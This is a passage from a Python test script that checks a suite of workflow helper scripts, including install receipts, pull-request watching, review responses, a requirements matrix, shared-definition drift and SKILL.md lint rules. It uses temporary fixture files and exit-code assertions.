     "--version", "1.2.0", "--out", rcp], 2, "receipt exists")
import hashlib as _hl
good = _hl.sha256(open(art, "rb").read()).hexdigest()
case("install_receipt verify accepts the same hash", IR + ["verify", "--receipt", rcp, "--sha256", good], 0, "hash ok")
case("install_receipt verify catches another file", IR + ["verify", "--receipt", rcp, "--sha256", "0" * 64], 1,
     "HASH MISMATCH")
case("install_receipt check reads the installed version", IR + ["check", "--receipt", rcp, "--installed",
     "app 1.2.0 (abcdef1)", "--sha256", good], 0, "installed matches")
case("install_receipt check catches the old version", IR + ["check", "--receipt", rcp, "--installed", "app 1.1.9"], 1,
     "INSTALLED VERSION DIFFERS")

PW = [PY, script("workflow/ship/scripts/pr_watch.py")]
def prj(name, **kw):
    base = {"number": 5, "state": "OPEN", "mergeable": "MERGEABLE", "reviewDecision": "REVIEW_REQUIRED",
            "statusCheckRollup": [{"name": "test", "status": "COMPLETED", "conclusion": "SUCCESS"}],
            "reviews": [], "comments": []}
    base.update(kw)
    return write(f"watch/{name}.json", json.dumps(base))
case("pr_watch red CI is an action", PW + [prj("red", statusCheckRollup=[{"name": "test", "status": "COMPLETED",
     "conclusion": "FAILURE"}])], 1, "CI red: test", "verdict=ACT")
case("pr_watch new comment after the last pass", PW + [prj("cm", comments=[{"body": "why?", "createdAt":
     "2026-12-08T12:00:00Z"}]), "--since", "2026-12-08T10:00:00Z"], 1, "new comment", "verdict=ACT")
case("pr_watch old comment is not new", PW + [prj("old", comments=[{"body": "why?", "createdAt":
     "2026-12-08T09:00:00Z"}]), "--since", "2026-12-08T10:00:00Z"], 0, "verdict=WAIT")
case("pr_watch approved and green", PW + [prj("ok", reviewDecision="APPROVED", headRefOid="c" * 40, statusCheckRollup=[
     {"name": "test", "status": "COMPLETED", "conclusion": "SUCCESS", "workflowName": "ci"}]), "--required", "test",
     "--head", "c" * 40], 0, "verdict=MERGE")
case("pr_watch merged stops", PW + [prj("done", state="MERGED")], 0, "verdict=DONE")

RR = [PY, script("workflow/review/scripts/review_response.py")]
resp_ok = write("resp/ok.md", "| Finding | Where | Decision | Commit | Test | Reply |\n|---|---|---|---|---|---|\n"
                "| 1 | a.ts:3 | fixed | abc1234 | rejects empty name | fixed in abc1234 |\n"
                "| 2 | b.ts:9 | refused | | | callers: none, see src/c.ts:4 |\n")
resp_bad = write("resp/bad.md", "| Finding | Where | Decision | Commit | Test | Reply |\n|---|---|---|---|---|---|\n"
                 "| 1 | a.ts:3 | fixed | | | |\n| 2 | b.ts:9 | asked | | | is this list ever empty? |\n")
case("review_response complete round", RR + [resp_ok], 0, "response ready: 2 findings")
case("review_response fixed without commit and an open question", RR + [resp_bad], 1,
     "1: fixed without a commit SHA", "1: fixed without the regression test", "2: still open (asked)")

CM2 = [PY, script("workflow/deliver-task/scripts/check_matrix.py")]
walk_req = open(os.path.join(WALK, "requirements.md"), encoding="utf-8").read()
task_id = re.search(r"^#\s+([^:\n]+):", walk_req, re.M).group(1).strip()
closing = write("close/requirements.md", walk_req + "\nMissed by internal review: 0\n")
deliv = write("close/deliveries.md", f"| {task_id} | 4 h | 5 h |\n")
case("check_matrix close needs the deliveries record", CM2 + [closing, "--stage", "close", "--spec", WSPEC], 1,
     "--deliveries <records.deliveries> is required", cwd=WALK)
case("check_matrix close passes with the record", CM2 + [closing, "--stage", "close", "--spec", WSPEC, "--deliveries", deliv], 0,
     "matrix ready for stage 'close'", cwd=WALK)
missed = write("close2/requirements.md", walk_req + "\nMissed by internal review: 2\n")
case("check_matrix close needs an incident line when review missed defects", CM2 + [missed, "--stage", "close", "--spec", WSPEC,
     "--deliveries", deliv], 1, "2 defects missed by internal review", cwd=WALK)

# check-twins: a shared definition that drifts, or that one file lost, fails with its name
tw = os.path.join(TMP, "twins")
for rel in subprocess.run([PY, os.path.join(ROOT, "tools", "check-twins.py"), "--list"], capture_output=True, text=True).stdout.replace(" == ", "\n").split("\n"):
    rel = rel.split(":")[0]
    if rel:
        write("twins/" + rel, open(os.path.join(ROOT, rel), encoding="utf-8").read())
TW = [PY, write("twins/tools/check-twins.py", open(os.path.join(ROOT, "tools", "check-twins.py"), encoding="utf-8").read())]
case("check-twins equal copies", TW, 0, "7 shared definitions, 0 failed")
cm_copy = os.path.join(tw, "core/workflow/deliver-task/scripts/check_matrix.py")
cm_text = open(cm_copy, encoding="utf-8").read()
write(os.path.relpath(cm_copy, TMP), cm_text.replace("not CHECKED.search(cell) or ", ""))
case("check-twins sees a drifted function", TW, 1, "check_matrix.py: cell_errors differs")
write(os.path.relpath(cm_copy, TMP), cm_text.replace("CHECKED = re", "OTHER = re"))
case("check-twins sees a lost constant", TW, 1, "check_matrix.py: CHECKED differs")

# walkthrough stays in sync with the scripts
case("walkthrough outputs match the scripts", ["bash", os.path.join(WALK, "regenerate.sh"), "--check"], 0, "outputs match")

# lint accepts only the exact fallback form: the physical "/.." form (breaks through a symlink) and any other default fail
for tag, line in (("physical dot-dot", 'SKILLS_DIR="${SKILLS_DIR:-<dir of this SKILL.md>/..}"'),
                  ("fixed folder", 'SKILLS_DIR="${SKILLS_DIR:-/opt/skills}"')):
    d = "sdir6" + tag.split()[0]
    write(f"{d}/skills/runner/scripts/go.py", "#!/usr/bin/env python3\n")
    os.chmod(os.path.join(TMP, f"{d}/skills/runner/scripts/go.py"), 0o755)
    write(f"{d}/skills/runner/SKILL.md", "---\nname: runner\ndescription: Runs go. Use when testing.\n---\n# x\n\n"
          f"Unset: run `{line}` first.\n\n```bash\n\"$SKILLS_DIR/runner/scripts/go.py\" --all\n```\n")
    case(f"lint refuses a {tag} SKILLS_DIR fallback", LINT + [os.path.join(TMP, d, "skills/runner")], 1,
         "uses $SKILLS_DIR with no fallback")

# rules that live in prose are pinned by a text check: a subagent brief carries the three fixed lines, and
# the shared-box checklist keeps its items (the friction of a loop that ran without the skills)
def has_text(name, rel, *needles):
    text = open(os.path.join(CORE, rel), encoding="utf-8").read()
    missing = [n for n in needles if n not in text]
    results.append(not missing)
    print(f"{'OK  ' if not missing else 'FAIL'} {name}" + (f" (missing {missing})" if missing else ""))

for skill in ("workflow/fast-lane", "workflow/deliver-task", "workflow/plan-and-execute", "workflow/ship-wave"):
    has_text(f"{skill.split('/')[1]} brief carries the three fixed lines", skill + "/SKILL.md",
             "subagent-brief.md", "skill mechanism", "never inferred", "skills used")
has_text("subagent-brief reference has the three lines", "workflow/plan-and-execute/references/subagent-brief.md",
         "invoke the entry skill", "skill mechanism", "evidence from the real environment", "bug or a defect", "Skills used:")
has_text("shared-environment checklist items", "quality/test-strategy/references/shared-environment.md",
         "worktree", "XDG_RUNTIME_DIR", "CARGO_TARGET_DIR", "main clone")
has_text("test-strategy and finish-line cite the shared-environment checklist", "quality/test-strategy/SKILL.md",
         "references/shared-environment.md")
has_text("finish-line cites the shared-environment checklist", "workflow/finish-line/SKILL.md",
         "test-strategy/references/shared-environment.md")

subprocess.run(["rm", "-rf", TMP])
print(f"{sum(results)} OK, {len(results) - sum(results)} failure(s)")
sys.exit(0 if all(results) else 1)
